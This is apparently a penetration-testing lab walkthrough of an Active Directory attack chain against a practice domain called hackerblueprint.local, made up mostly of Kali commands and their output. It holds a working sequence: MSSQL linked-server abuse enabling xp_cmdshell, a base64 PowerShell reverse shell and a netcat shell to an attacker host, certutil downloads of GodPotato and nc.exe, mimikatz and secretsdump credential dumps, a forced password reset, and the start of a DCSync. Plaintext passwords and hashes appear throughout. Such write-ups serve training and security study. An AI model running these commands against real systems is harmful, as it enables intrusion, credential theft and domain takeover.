# AD Chain 15 — hackerblueprint.local

**Domain:** hackerblueprint.local
**Starting creds:** `j.powell : Autumn2024$`

## DC01 — 10.0.2.9 (Domain Controller)

| Port                          | Service         | Version                | Attack relevance            |
| ----------------------------- | --------------- | ---------------------- | --------------------------- |
| 53                            | DNS             | Simple DNS Plus        | Confirms DC; DNS lookups    |
| 88                            | Kerberos        | MS Windows Kerberos    | AS-REP roast, Kerberoast    |
| 135                           | msrpc           | —                      | RPC enumeration             |
| 139                           | netbios-ssn     | —                      | Legacy SMB/NetBIOS          |
| 389                           | LDAP            | AD LDAP                | BloodHound, user/group enum |
| 445                           | microsoft-ds    | SMB (signing required) | Shares, nxc enum            |
| 464                           | kpasswd5        | —                      | Kerberos password change    |
| 593                           | ncacn_http      | RPC over HTTP          | RPC                         |
| 636                           | LDAPS           | tcpwrapped             | LDAP over SSL               |
| 3268                          | LDAP GC         | AD Global Catalog      | Forest-wide enum            |
| 3269                          | LDAPS GC        | tcpwrapped             | GC over SSL                 |
| 5985                          | WinRM           | MS HTTPAPI 2.0         | evil-winrm shell w/ creds   |
| 9389                          | ADWS            | .NET Message Framing   | AD Web Services             |
| 47001                         | WinRM (HTTPAPI) | MS HTTPAPI 2.0         | WinRM listener              |
| 49664-49668                   | msrpc (dynamic) | —                      | RPC dynamic ports           |
| 52238                         | ncacn_http      | RPC over HTTP          | RPC                         |
| 52239,52242,52249,52258,61713 | unknown         | —                      | RPC dynamic                 |

- **SMB signing:** enabled and **required** (no SMB relay to the DC)
- **Clock skew:** ~16h — watch for Kerberos time errors; sync Kali if needed

## CLIENT-1 — 10.0.2.128

| Port | Service | Version | Attack relevance |
|------|---------|---------|------------------|
| 135 | msrpc | — | RPC enumeration |
| 139 | netbios-ssn | — | Legacy SMB/NetBIOS |
| 445 | microsoft-ds | SMB (signing NOT required) | **SMB relay candidate**, nxc enum |
| 1433 | MSSQL | SQL Server 2022 RTM | mssqlclient, xp_cmdshell, DB links |
| 5040 | unknown | — | — |
| 7680 | pando-pub | Windows Update delivery | — |
| 49664-49671 | msrpc (dynamic) | — | RPC dynamic ports |

- **SMB signing:** enabled but **NOT required** → possible NTLM relay target

## CLIENT-2 — 10.0.2.129

| Port        | Service         | Version                 | Attack relevance                   |
| ----------- | --------------- | ----------------------- | ---------------------------------- |
| 135         | msrpc           | —                       | RPC enumeration                    |
| 139         | netbios-ssn     | —                       | Legacy SMB/NetBIOS                 |
| 445         | microsoft-ds    | SMB                     | Shares, nxc enum                   |
| 1433        | MSSQL           | SQL Server 2022 RTM     | mssqlclient, xp_cmdshell, DB links |
| 5040        | unknown         | —                       | —                                  |
| 7680        | pando-pub       | Windows Update delivery | —                                  |
| 49664-49671 | msrpc (dynamic) | —                       | RPC dynamic ports                  |

First, we check smb shares of every host. 
```
┌──(kali㉿kali)-[~/ADchain/15]  
└─$ netexec smb targets.txt -u j.powell -p 'Autumn2024$' --shares  
SMB 10.0.2.129 445 CLIENT-2 [*] Windows 10 / Server 2019 Build 19041 x64 (name:CLIENT-2) (domain:hackerblueprint.local) (signing:False) (SMBv1:None)  
SMB 10.0.2.128 445 CLIENT-1 [*] Windows 10 / Server 2019 Build 19041 x64 (name:CLIENT-1) (domain:hackerblueprint.local) (signing:False) (SMBv1:None)  
SMB 10.0.2.9 445 DC01 [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hackerblueprint.local) (signing:True) (SMBv1:None) (Null Auth:True)  
SMB 10.0.2.129 445 CLIENT-2 [+] hackerblueprint.local\j.powell:Autumn2024$  
SMB 10.0.2.128 445 CLIENT-1 [+] hackerblueprint.local\j.powell:Autumn2024$  
SMB 10.0.2.129 445 CLIENT-2 [*] Enumerated shares  
SMB 10.0.2.129 445 CLIENT-2 Share Permissions Remark  
SMB 10.0.2.129 445 CLIENT-2 ----- ----------- ------  
SMB 10.0.2.129 445 CLIENT-2 ADMIN$ Remote Admin  
SMB 10.0.2.129 445 CLIENT-2 C$ Default share  
SMB 10.0.2.129 445 CLIENT-2 IPC$ READ Remote IPC  
SMB 10.0.2.9 445 DC01 [+] hackerblueprint.local\j.powell:Autumn2024$  
SMB 10.0.2.128 445 CLIENT-1 [*] Enumerated shares  
SMB 10.0.2.128 445 CLIENT-1 Share Permissions Remark  
SMB 10.0.2.128 445 CLIENT-1 ----- ----------- ------  
SMB 10.0.2.128 445 CLIENT-1 ADMIN$ Remote Admin  
SMB 10.0.2.128 445 CLIENT-1 Backups READ  
SMB 10.0.2.128 445 CLIENT-1 C$ Default share  
SMB 10.0.2.128 445 CLIENT-1 IPC$ READ Remote IPC  
SMB 10.0.2.9 445 DC01 [*] Enumerated shares  
SMB 10.0.2.9 445 DC01 Share Permissions Remark  
SMB 10.0.2.9 445 DC01 ----- ----------- ------  
SMB 10.0.2.9 445 DC01 ADMIN$ Remote Admin  
SMB 10.0.2.9 445 DC01 C$ Default share  
SMB 10.0.2.9 445 DC01 IPC$ READ Remote IPC  
SMB 10.0.2.9 445 DC01 NETLOGON READ Logon server share  
SMB 10.0.2.9 445 DC01 SYSVOL READ Logon server share
```

`ADMIN$, C$, IPC$, NETLOGON, SYSVOL` are default shares. Backups is not a default share. Maybe we can do something there.

```
┌──(kali㉿kali)-[~/ADchain/15]
└─$ impacket-mssqlclient -port 1433 hackerblueprint.local/j.powell:'Autumn2024$'@10.0.2.128 -window    

SQL (HACKERBLUEPRINT\j.powell  guest@master)> enum_impersonate
execute as   database   permission_name   state_desc   grantee   grantor   
----------   --------   ---------------   ----------   -------   -------   

SQL (HACKERBLUEPRINT\j.powell  guest@master)> enum_links
SRV_NAME   SRV_PROVIDERNAME   SRV_PRODUCT   SRV_DATASOURCE        SRV_PROVIDERSTRING   SRV_LOCATION   SRV_CAT   

ARCHIVE    MSOLEDBSQL                       CLIENT-1\SQLEXPRESS   NULL                 NULL           NULL      
CL2SQL     MSOLEDBSQL                       CLIENT-2              NULL                 NULL           NULL      
CLIENT-1   SQLNCLI            SQL Server    CLIENT-1              NULL                 NULL           NULL      
SELFRPT    MSOLEDBSQL                       CLIENT-1              NULL                 NULL           NULL      
```

Obtained two files from backup share. `README.txt` and `reporting_archive.bak`
```
┌──(kali㉿kali)-[~/ADchain/15]
└─$ impacket-smbclient hackerblueprint.local/j.powell:'Autumn2024$'@10.0.2.128  
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

Type help for list of commands
# ls
[-] No share selected
# dir
*** Unknown syntax: dir
# use backups
# ls
drw-rw-rw-          0  Fri Nov 13 19:35:01 2026 .
drw-rw-rw-          0  Fri Nov 13 19:35:01 2026 ..
-rw-rw-rw-         71  Fri Nov 13 19:35:01 2026 README.txt
-rw-rw-rw-       4096  Fri Nov 13 19:35:01 2026 reporting_archive.bak
# mget *
[*] Downloading README.txt
[*] Downloading reporting_archive.bak
# quit
*** Unknown syntax: quit
# exit
```

Strings could not grep anything so we give up on that. .bak could imply a database backup. So we could try hitting the MSSQL which we scanned earlier.
```
┌──(kali㉿kali)-[~/ADchain/15]
└─$ netexec mssql 10.0.2.128 -u j.powell -p 'Autumn2024$' 
/usr/lib/python3/dist-packages/impacket/mssql/version.py:182: SyntaxWarning: 'return' in a 'finally' block
  return string
MSSQL       10.0.2.128      1433   CLIENT-1         [*] Windows 10 / Server 2019 Build 19041 (name:CLIENT-1) (domain:hackerblueprint.local) (EncryptionReq:False)   
MSSQL       10.0.2.128      1433   CLIENT-1         [+] hackerblueprint.local\j.powell:Autumn2024$ 

┌──(kali㉿kali)-[~/ADchain/15]
└─$ impacket-mssqlclient -port 1433 hackerblueprint.local/j.powell:'Autumn2024$'@10.0.2.128 -window    
```

We checked the database and its all default databases. So we did not try to enumerate further
```
SQL (HACKERBLUEPRINT\j.powell  guest@master)> enum_db
name     is_trustworthy_on   
------   -----------------   
master                   0   
tempdb                   0   
model                    0   
msdb                     1   
```

From hacktricks, apparently we can get in by [Abusing MSSQL trusted Links](https://hacktricks.wiki/en/network-services-pentesting/pentesting-mssql-microsoft-sql-server/index.html#abusing-mssql-trusted-links). 
```
SQL (HACKERBLUEPRINT\j.powell  guest@master)> enum_links
SRV_NAME   SRV_PROVIDERNAME   SRV_PRODUCT   SRV_DATASOURCE        SRV_PROVIDERSTRING   SRV_LOCATION   SRV_CAT   
--------   ----------------   -----------   -------------------   ------------------   ------------   -------   
ARCHIVE    MSOLEDBSQL                       CLIENT-1\SQLEXPRESS   NULL                 NULL           NULL      
CL2SQL     MSOLEDBSQL                       CLIENT-2              NULL                 NULL           NULL      
CLIENT-1   SQLNCLI            SQL Server    CLIENT-1              NULL                 NULL           NULL      
SELFRPT    MSOLEDBSQL                       CLIENT-1              NULL                 NULL           NULL      
Linked Server   Local Login   Is Self Mapping   Remote Login   
-------------   -----------   ---------------   ------------   
SQL (HACKERBLUEPRINT\j.powell  guest@master)> EXEC ('SELECT SUSER_NAME(), IS_SRVROLEMEMBER(''sysadmin'')') AT [SELFRPT];
-   -   
0   0   
SQL (HACKERBLUEPRINT\j.powell  guest@master)> EXEC ('SELECT SUSER_NAME(), IS_SRVROLEMEMBER(''sysadmin'')') AT [ARCHIVE];
ERROR(CLIENT-1): Line 1: Server 'ARCHIVE' is not configured for RPC.
SQL (HACKERBLUEPRINT\j.powell  guest@master)> EXEC ('SELECT SUSER_NAME(), IS_SRVROLEMEMBER(''sysadmin'')') AT [CL2SQL];
-   -   
1   1   
SQL (HACKERBLUEPRINT\j.powell  guest@master)> EXEC ('SELECT SUSER_NAME(), IS_SRVROLEMEMBER(''sysadmin'')') AT [CLIENT-1];
ERROR(CLIENT-1): Line 1: Could not connect to server 'CLIENT-1' because '' is not defined as a remote login at the server. Verify that you have specified the correct login name. .
```

We found out that we have sysadmin privilege at CL2SQL.
```
SQL (HACKERBLUEPRINT\j.powell  guest@master)> use_link CL2SQL
SQL >CL2SQL (linksvc  dbo@master)> enable_xp_cmdshell                                                                                                       
INFO(CLIENT-2): Line 196: Configuration option 'show advanced options' changed from 1 to 1. Run the RECONFIGURE statement to install.                       
INFO(CLIENT-2): Line 196: Configuration option 'xp_cmdshell' changed from 0 to 1. Run the RECONFIGURE statement to install.                                 
SQL >CL2SQL (linksvc  dbo@master)> xp_cmdshell whoami                                                                                                       
output                                                                                                                                                      
----------------------------                                                                                                                                
hackerblueprint\svc.datasync                                                                                                                                
NULL    
```

Throw a reverse shell back to us. Get the `<BASE64_BLOB>` from revshells.com PowerShell #3 (Base64).
```
xp_cmdshell powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMAAuADIALgAxADMAMAAiACwANAA0ADMAKQA7ACQAcwB0AHIAZQBhAG0AIAA9ACAAJABjAGwAaQBlAG4AdAAuAEcAZQB0AFMAdAByAGUAYQBtACgAKQA7AFsAYgB5AHQAZQBbAF0AXQAkAGIAeQB0AGUAcwAgAD0AIAAwAC4ALgA2ADUANQAzADUAfAAlAHsAMAB9ADsAdwBoAGkAbABlACgAKAAkAGkAIAA9ACAAJABzAHQAcgBlAGEAbQAuAFIAZQBhAGQAKAAkAGIAeQB0AGUAcwAsACAAMAAsACAAJABiAHkAdABlAHMALgBMAGUAbgBnAHQAaAApACkAIAAtAG4AZQAgADAAKQB7ADsAJABkAGEAdABhACAAPQAgACgATgBlAHcALQBPAGIAagBlAGMAdAAgAC0AVAB5AHAAZQBOAGEAbQBlACAAUwB5AHMAdABlAG0ALgBUAGUAeAB0AC4AQQBTAEMASQBJAEUAbgBjAG8AZABpAG4AZwApAC4ARwBlAHQAUwB0AHIAaQBuAGcAKAAkAGIAeQB0AGUAcwAsADAALAAgACQAaQApADsAJABzAGUAbgBkAGIAYQBjAGsAIAA9ACAAKABpAGUAeAAgACQAZABhAHQAYQAgADIAPgAmADEAIAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwAgACkAOwAkAHMAZQBuAGQAYgBhAGMAawAyACAAPQAgACQAcwBlAG4AZABiAGEAYwBrACAAKwAgACIAUABTACAAIgAgACsAIAAoAHAAdwBkACkALgBQAGEAdABoACAAKwAgACIAPgAgACIAOwAkAHMAZQBuAGQAYgB5AHQAZQAgAD0AIAAoAFsAdABlAHgAdAAuAGUAbgBjAG8AZABpAG4AZwBdADoAOgBBAFMAQwBJAEkAKQAuAEcAZQB0AEIAeQB0AGUAcwAoACQAcwBlAG4AZABiAGEAYwBrADIAKQA7ACQAcwB0AHIAZQBhAG0ALgBXAHIAaQB0AGUAKAAkAHMAZQBuAGQAYgB5AHQAZQAsADAALAAkAHMAZQBuAGQAYgB5AHQAZQAuAEwAZQBuAGcAdABoACkAOwAkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA

rlwrap -cAr nc -lnvp 443
```

Caught reverse shell on port 443. Proof.txt found in `/Administrator/Desktop`.
```
PS C:\Users> whoami /all

USER INFORMATION
----------------

User Name                    SID                                           
============================ ==============================================
hackerblueprint\svc.datasync S-1-5-21-2003467639-2978590640-3136391958-1105


GROUP INFORMATION
-----------------

Group Name                                 Type             SID                                                             Attributes                                
Everyone                                   Well-known group S-1-1-0                                                         Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                              Alias            S-1-5-32-545                                                    Mandatory group, Enabled by default, Enabled group
BUILTIN\Performance Monitor Users          Alias            S-1-5-32-558                                                    Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\SERVICE                       Well-known group S-1-5-6                                                         Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                              Well-known group S-1-2-1                                                         Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users           Well-known group S-1-5-11                                                        Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization             Well-known group S-1-5-15                                                        Mandatory group, Enabled by default, Enabled group
NT SERVICE\MSSQLSERVER                     Well-known group S-1-5-80-3880718306-3832830129-1677859214-2598158968-1052248003 Enabled by default, Enabled group, Group owner    
LOCAL                                      Well-known group S-1-2-0                                                         Mandatory group, Enabled by default, Enabled group
Authentication authority asserted identity Well-known group S-1-18-1                                                        Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level       Label            S-1-16-12288                                                                                              

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeShutdownPrivilege           Shut down the system                      Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeUndockPrivilege             Remove computer from docking station      Disabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
SeTimeZonePrivilege           Change the time zone                      Disabled


USER CLAIMS INFORMATION
-----------------------

User claims unknown.

Kerberos support for Dynamic Access Control on this device has been disabled.

```

Start another listener at port 135.
```
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\NET Framework Setup\NDP"

certutil -urlcache -f http://10.0.2.130/GodPotato-NET4.exe Godpotato.exe
certutil -urlcache -f http://10.0.2.130/nc.exe nc.exe

./Godpotato.exe -cmd "cmd /c C:\Windows\Temp\nc.exe 10.0.2.130 135 -e cmd.exe"
```

We have upgraded our shell to nt authority. Upload mimikatz. Now we can dump mimikatz.
```
./mimikatz.exe
mimikatz # privilege::debug
mimikatz # sekurlsa::logonPasswords

Authentication Id : 0 ; 357840 (00000000:000575d0)
Session           : Service from 0
User Name         : svc.datasync
Domain            : HACKERBLUEPRINT
Logon Server      : DC01
Logon Time        : 11/30/2026 1:49:24 PM
SID               : S-1-5-21-2003467639-2978590640-3136391958-1105
        msv :
         [00000003] Primary
         * Username : svc.datasync
         * Domain   : HACKERBLUEPRINT
         * NTLM     : 6cc2d44a5a8123200b9de6746a2d13f9
         * SHA1     : 00b1f381e2ac3be463c3ac4c53234135deeb3263
         * DPAPI    : 44d7627dd46541ed1a2cec59c134d0e9
        tspkg :
        wdigest :
         * Username : svc.datasync
         * Domain   : HACKERBLUEPRINT
         * Password : (null)
        kerberos :
         * Username : svc.datasync
         * Domain   : HACKERBLUEPRINT.LOCAL
         * Password : (null)
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 69410 (00000000:00010f22)
Session           : Interactive from 1
User Name         : DWM-1
Domain            : Window Manager
Logon Server      : (null)
Logon Time        : 11/30/2026 1:47:20 PM
SID               : S-1-5-90-0-1
        msv :
         [00000003] Primary
         * Username : CLIENT-2$
         * Domain   : HACKERBLUEPRINT
         * NTLM     : 0999c30ed23945378837ade07836a540
         * SHA1     : f64f2920c10a3d0b933af78ea57e90c0ff9e8476
         * DPAPI    : f64f2920c10a3d0b933af78ea57e90c0
        tspkg :
        wdigest :
         * Username : CLIENT-2$
         * Domain   : HACKERBLUEPRINT
         * Password : (null)
        kerberos :
         * Username : CLIENT-2$
         * Domain   : hackerblueprint.local
         * Password : T[$SK>b&MqAsR@4`Ya#43\J-?  .QdNd9MpZQgpd?,Mll#P =k?&_A33Pt5g,5o@]gNBGlCwv7K9u"Il<ZS0_`0SRG)\*^caa#X0@R3V[;c9v5ZF/w>QoNuD
        ssp :
        credman :
        cloudap :

mimikatz # lsadump::sam

User : Administrator
Hash NTLM: c0ced2de918b4a7c1b9f4efd225dd503

RID  : 000003e9 (1001)
User : Lucas
Hash NTLM: e618ab47ea4179bb6199a16daff38b5b
```

Enumerate users.
```
PS C:\Users\Administrator\Desktop> net users /domain
The request will be processed at a domain controller for domain hackerblueprint.local.


User accounts for \\DC01.hackerblueprint.local

-------------------------------------------------------------------------------
Administrator            d.mercer                 Guest                    
h.gupta                  j.powell                 k.obrien                 
krbtgt                   m.flores                 r.chen                   
svc.adsync               svc.datasync             svc.mssql                
t.walsh                  

```

Nothing stuck for awhile. Lucas account only works for CLIENT-2 from credspray. Add j.powell to admin group. Now CLIENT-2 can be reached over SMB with the starting credential
```
net localgroup administrators j.powell /add
```

```
┌──(kali㉿kali)-[~/ADchain/15]
└─$ impacket-secretsdump hackerblueprint.local/j.powell:'Autumn2024$'@10.0.2.129
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Service RemoteRegistry is in stopped state
[*] Service RemoteRegistry is disabled, enabling it
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0x9afd4fb98f8404af14b292c62d47e1dc
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:c0ced2de918b4a7c1b9f4efd225dd503:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:36763f8ed56c9ff85cb1f7d32fc0bb98:::
Lucas:1001:aad3b435b51404eeaad3b435b51404ee:e618ab47ea4179bb6199a16daff38b5b:::
[*] Dumping cached domain logon information (domain/username:hash)
HACKERBLUEPRINT.LOCAL/svc.datasync:$DCC2$10240#svc.datasync#9ac2fbace37742c902c246d2abca38bc: (2026-11-30 21:49:24+00:00)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC 
HACKERBLUEPRINT\CLIENT-2$:aes256-cts-hmac-sha1-96:86a51d7484f6519447de234a7710af0d92a8c32bdfd55ee4e358d261ef200bd9
HACKERBLUEPRINT\CLIENT-2$:aes128-cts-hmac-sha1-96:fed86627e127f96686b81de2c8c98870
HACKERBLUEPRINT\CLIENT-2$:des-cbc-md5:75bc15a17cfd4c3b
HACKERBLUEPRINT\CLIENT-2$:plain_password_hex:54005b00240053004b003e00620026004d007100410073005200400034006000590061002300340033005c004a002d003f00200020002e00510064004e00640039004d0070005a0051006700700064003f002c004d006c006c002300500020003d006b003f0026005f0041003300330050007400350067002c0035006f0040005d0067004e00420047006c0043007700760037004b0039007500220049006c003c005a00530030005f006000300053005200470029005c002a005e0063006100610023005800300040005200330056005b003b0063003900760035005a0046002f0077003e0051006f004e0075004400
HACKERBLUEPRINT\CLIENT-2$:aad3b435b51404eeaad3b435b51404ee:0999c30ed23945378837ade07836a540:::
[*] DPAPI_SYSTEM 
dpapi_machinekey:0x101026860d310c1a9f9c09b68b3ac36a45b235cc
dpapi_userkey:0x800d48e7ce60dec5446ec17d4423859bac3047ab
[*] NL$KM 
 0000   51 68 12 90 4D 59 85 AB  4D C9 9E D7 D0 1D 15 88   Qh..MY..M.......
 0010   CA 41 B3 15 12 F9 B5 20  F6 C6 B9 E3 10 80 10 D7   .A..... ........
 0020   9B 8A 03 CC 2F 15 F4 91  C7 0E C9 CF 07 DF 45 D6   ..../.........E.
 0030   0B D8 B5 F5 32 47 9C 8C  43 C1 D9 64 CA 46 1E D5   ....2G..C..d.F..
NL$KM:516812904d5985ab4dc99ed7d01d1588ca41b31512f9b520f6c6b9e3108010d79b8a03cc2f15f491c70ec9cf07df45d60bd8b5f532479c8c43c1d964ca461ed5
[*] _SC_MSSQLSERVER 
HACKERBLUEPRINT\svc.datasync:jfs#Y#TStNrc8_4k44FMG_ZRm
[*] _SC_ReportSync 
HACKERBLUEPRINT\d.mercer:Helpdesk2024!
[*] Cleaning up... 
[*] Stopping service RemoteRegistry
[*] Restoring the disabled state for service RemoteRegistry
```

`d.mercer:Helpdesk2024!`
Check LDAP and collect data to bloodhound.
```
┌──(kali㉿kali)-[~/ADchain/15]
└─$ netexec ldap 10.0.2.9 -u d.mercer -p 'Helpdesk2024!'                           
LDAP        10.0.2.9        389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:hackerblueprint.local) (signing:None) (channel binding:No TLS cert)                                                                                                                                         
LDAP        10.0.2.9        389    DC01             [+] hackerblueprint.local\d.mercer:Helpdesk2024! 

┌──(kali㉿kali)-[~/ADchain/15]
└─$ netexec ldap 10.0.2.9 -u d.mercer -p 'Helpdesk2024!' --bloodhound -c All --dns-server 10.0.2.9  
LDAP        10.0.2.9        389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:hackerblueprint.local) (signing:None) (channel binding:No TLS cert) 
LDAP        10.0.2.9        389    DC01             [+] hackerblueprint.local\d.mercer:Helpdesk2024! 
LDAP        10.0.2.9        389    DC01             Resolved collection methods: acl, adcs, container, dcom, group, localadmin, loggedon, objectprops, psremote, rdp, session, trusts                                                                                                                                   
LDAP        10.0.2.9        389    DC01             Excluded collection methods: 
LDAP        10.0.2.9        389    DC01             Bloodhound data collection completed in 0M 5S
LDAP        10.0.2.9        389    DC01             Collecting ADCS data (CertiHound)...
LDAP        10.0.2.9        389    DC01             Found 0 certificate templates
LDAP        10.0.2.9        389    DC01             Found 0 Enterprise CAs
LDAP        10.0.2.9        389    DC01             Compressing output into /home/kali/.nxc/logs/DC01_10.0.2.9_2026-11-30_072348_bloodhound.zip
```

d.mercer has outbound permission on 3 objects. In particular, he has GenericAll on m.flores.
```
## From bloodhound

Linux Abuse
Use samba's net tool to change the user's password. The credentials can be supplied in cleartext or prompted interactively if omitted from the command line. The new password will be prompted if omitted from the command line.

net rpc password "TargetUser" "newP@ssword2022" -U "DOMAIN"/"ControlledUser"%"Password" -S "DomainController"
```

Notes:
**The actual rule**

**Default to Linux Abuse from Kali whenever a remote method exists — which is almost always.** You stay on your attack box, keep all your tools, touch nothing on the target, and dodge AV. For OSCP this is the preferred path for the large majority of edges.

**You do NOT need to log into a pwned Windows box just because the panel shows a "Windows Abuse" tab.** That tab is there for operators working from Windows — it's an alternative, not a required step.

So time to reset password.
```
net rpc password m.flores 'newP@ssword2022' -U hackerblueprint.local/d.mercer%'Helpdesk2024!' -S 10.0.2.9
```

Confirm the account password reset worked with smb on the target ips.
```
┌──(kali㉿kali)-[~/ADchain/15]
└─$ nxc smb targets.txt -u 'm.flores' -p 'newP@ssword2022'                                          
SMB         10.0.2.9        445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hackerblueprint.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)                                                                                                                          
SMB         10.0.2.128      445    CLIENT-1         [*] Windows 10 / Server 2019 Build 19041 x64 (name:CLIENT-1) (domain:hackerblueprint.local) (signing:False) (SMBv1:False)                                                                                                                                           
SMB         10.0.2.9        445    DC01             [+] hackerblueprint.local\m.flores:newP@ssword2022 
SMB         10.0.2.129      445    CLIENT-2         [*] Windows 10 / Server 2019 Build 19041 x64 (name:CLIENT-2) (domain:hackerblueprint.local) (signing:False) (SMBv1:False)                                                                                                                                           
SMB         10.0.2.128      445    CLIENT-1         [+] hackerblueprint.local\m.flores:newP@ssword2022 (Pwn3d!)
SMB         10.0.2.129      445    CLIENT-2         [+] hackerblueprint.local\m.flores:newP@ssword2022 (Pwn3d!)
Running nxc against 3 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

Login to CLIENT-1 with impacket-psexec and flag is at `/Users/Administrator/Desktop`
```
┌──(kali㉿kali)-[~/ADchain/15]
└─$ impacket-psexec hackerblueprint.local/m.flores:'newP@ssword2022'@10.0.2.128 
```

```
┌──(kali㉿kali)-[~/ADchain/15]
└─$ impacket-secretsdump hackerblueprint.local/m.flores:'newP@ssword2022'@10.0.2.128
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Service RemoteRegistry is in stopped state
[*] Service RemoteRegistry is disabled, enabling it
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0x73665c732d8fb52686afaab879979c7f
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:c0ced2de918b4a7c1b9f4efd225dd503:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:384eff55a840abc817cb512c3ce20917:::
Julia:1001:aad3b435b51404eeaad3b435b51404ee:e618ab47ea4179bb6199a16daff38b5b:::
[*] Dumping cached domain logon information (domain/username:hash)
HACKERBLUEPRINT.LOCAL/svc.mssql:$DCC2$10240#svc.mssql#c18001d3499a4e89e8e04f50a8f86c7a: (2026-11-30 21:49:17+00:00)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC 
HACKERBLUEPRINT\CLIENT-1$:aes256-cts-hmac-sha1-96:94a32fb25bb8caa7c6fb6b1002346405edef45d63cc211b17d86f0d62ff52687
HACKERBLUEPRINT\CLIENT-1$:aes128-cts-hmac-sha1-96:80a34fb20393e5b0f82021d80a2dccd8
HACKERBLUEPRINT\CLIENT-1$:des-cbc-md5:58baf85e67dfb93e
HACKERBLUEPRINT\CLIENT-1$:plain_password_hex:5d00320047004c00630041003a005c003c005d0076006e004a002a006100600077003c004f00540077006100200023004a0068004000530073002c00360033006a004e0076002500230061007900400039002200300061003b0064006500680053002300530054004a002f00540062004b005b006b003f0029002900570060003d0078002a00360058002600500052007a0025005600200033005600210030005f0066004e00250070004d00770042003800670043002e00460037004200370037006a004500480025005800540051005e004b004a0053005c004f0045002f004a00350044005a003a005b002d004a00
HACKERBLUEPRINT\CLIENT-1$:aad3b435b51404eeaad3b435b51404ee:eed1668d4f785193adcb0298e3d227e1:::
[*] DPAPI_SYSTEM 
dpapi_machinekey:0x157487b5947a74f95b5518cc0b763525afdbcd6a
dpapi_userkey:0x3343cb18c5c6e96a4b3c179bdc159cb7bfeca463
[*] NL$KM 
 0000   83 5D 3D 93 74 28 CE 0D  3B A1 5E F5 99 05 43 DA   .]=.t(..;.^...C.
 0010   CD 15 DE 61 E2 56 7A 68  92 39 F7 1F C4 20 19 E1   ...a.Vzh.9... ..
 0020   D1 BD 68 56 75 9F 82 9F  65 4E 7E C5 C5 E2 EE 27   ..hVu...eN~....'
 0030   ED 80 ED 9E E1 D3 0D 15  F1 F0 78 6A 75 48 81 76   ..........xjuH.v
NL$KM:835d3d937428ce0d3ba15ef5990543dacd15de61e2567a689239f71fc42019e1d1bd6856759f829f654e7ec5c5e2ee27ed80ed9ee1d30d15f1f0786a75488176
[*] _SC_ADSyncAgent 
HACKERBLUEPRINT\svc.adsync:DirSync#Win2024
[*] _SC_MSSQLSERVER 
HACKERBLUEPRINT\svc.mssql:VsGehWGnXyVz9V4c#D#FaBdTD
[*] Cleaning up... 
[*] Stopping service RemoteRegistry
[*] Restoring the disabled state for service RemoteRegistry
```

`svc.adsync:DirSync#Win2024` and `svc.mssql:VsGehWGnXyVz9V4c#D#FaBdTD` credentials.
From bloodhound, svc.adsync can perform a dcsync attack.
```
You may perform a dcsync attack to get the password hash of an arbitrary principal using impacket's secretsdump.py example script:

secretsdump.py 'testlab.local'/'Administrator':'Password'@'DOMAINCONTROLLER'

You can also perform the more complicated ExtraSids attack to hop domain trusts. For information on this see the blog post by harmj0y in the references tab.
```

```
impacket-secretsdump hackerblueprint.local/svc.adsync:'DirSync#Win2024'@10.0.2.9
┌──(kali㉿kali)-[~/ADchain/15]
└─$ impacket-secretsdump hackerblueprint.local/svc.adsync:'DirSync#Win2024'@10.0.2.9
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied 
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
